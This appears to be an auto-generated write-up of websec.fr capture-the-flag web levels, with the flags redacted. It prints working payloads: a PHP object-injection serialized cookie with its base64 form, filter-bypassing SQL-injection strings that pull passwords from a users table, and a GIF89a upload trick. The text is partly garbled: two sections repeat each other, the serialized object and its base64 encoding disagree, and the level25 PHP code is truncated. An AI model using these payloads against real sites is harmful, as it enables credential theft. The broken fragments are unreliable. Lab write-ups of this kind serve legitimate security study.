# websec fr

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BA3636A41FBC718F`
> Repository: jesusgavancho/obsidian
> Original path: labs/web/websec-fr.md
> Source: https://github.com/jesusgavancho/obsidian/blob/74b027cff8d3e1b8cc448ba8fbb89b87b24f6dfc/labs/web/websec-fr.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

There is a PHP object injection vulnerability in the leet_hax0r cookie. We first create a malicious serialized object: O:3:"SQL":1:{s:5:"query";s:49:"SELECT password as username FROM users WHERE id=1";} Then we base64 encode it and set it as the cookie: TzozOiJTUUwiOjE6e3M6NToicXVlcnkiO3M6Mzc6IlNFTEVDVCBwYXNzd29yZCBGUk9NIHVzZXJzIFdIRVJFIGlkPTEiO30= After refreshing the page, we get the flag: <REDACTED_FLAG>

## Concept

There is a PHP object injection vulnerability in the leet_hax0r cookie. We first create a malicious serialized object: O:3:"SQL":1:{s:5:"query";s:49:"SELECT password as username FROM users WHERE id=1";} Then we base64 encode it and set it as the cookie: TzozOiJTUUwiOjE6e3M6NToicXVlcnkiO3M6Mzc6IlNFTEVDVCBwYXNzd29yZCBGUk9NIHVzZXJzIFdIRVJFIGlkPTEiO30= After refreshing the page, we get the flag: <REDACTED_FLAG>

## Objective

Reproduce the documented solution for websec fr and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- level01
- level02
- level08
- level25

## Tools

file

## Phases

### analysis: level01

Payload Response

Documented artifact:
<REDACTED_FLAG>

**Expected:** 1/**/union/**/select/**/null,password/**/from/**/users/**/limit/**/2,1;--
Other User Details:

### analysis: level02

Payload Response

Documented artifact:
<REDACTED_FLAG>

**Expected:** 1/**/uniunionon/**/selselectect/**/null,password/**/frfromom/**/users;--

### analysis: level08

Flag: <REDACTED_FLAG>

```php
GIF89a1
```

### analysis: level25

TBD Source Php wrappers won't work since we are required to put "flag" in the value for the parameter. Tried this attack but got 414 Request-URI Too Large.

Documented artifact:
 $v)
    if (stripos($v, 'flag') !== false)
        die('You are not allowed to get the flag, sorry :/');

include $_GET['page'] . '.txt';

?>

## Source

- Repository: `jesusgavancho/obsidian`
- Path: `labs/web/websec-fr.md`
- Commit: `74b027cff8d3e1b8cc448ba8fbb89b87b24f6dfc`
- URL: https://github.com/jesusgavancho/obsidian/blob/74b027cff8d3e1b8cc448ba8fbb89b87b24f6dfc/labs/web/websec-fr.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
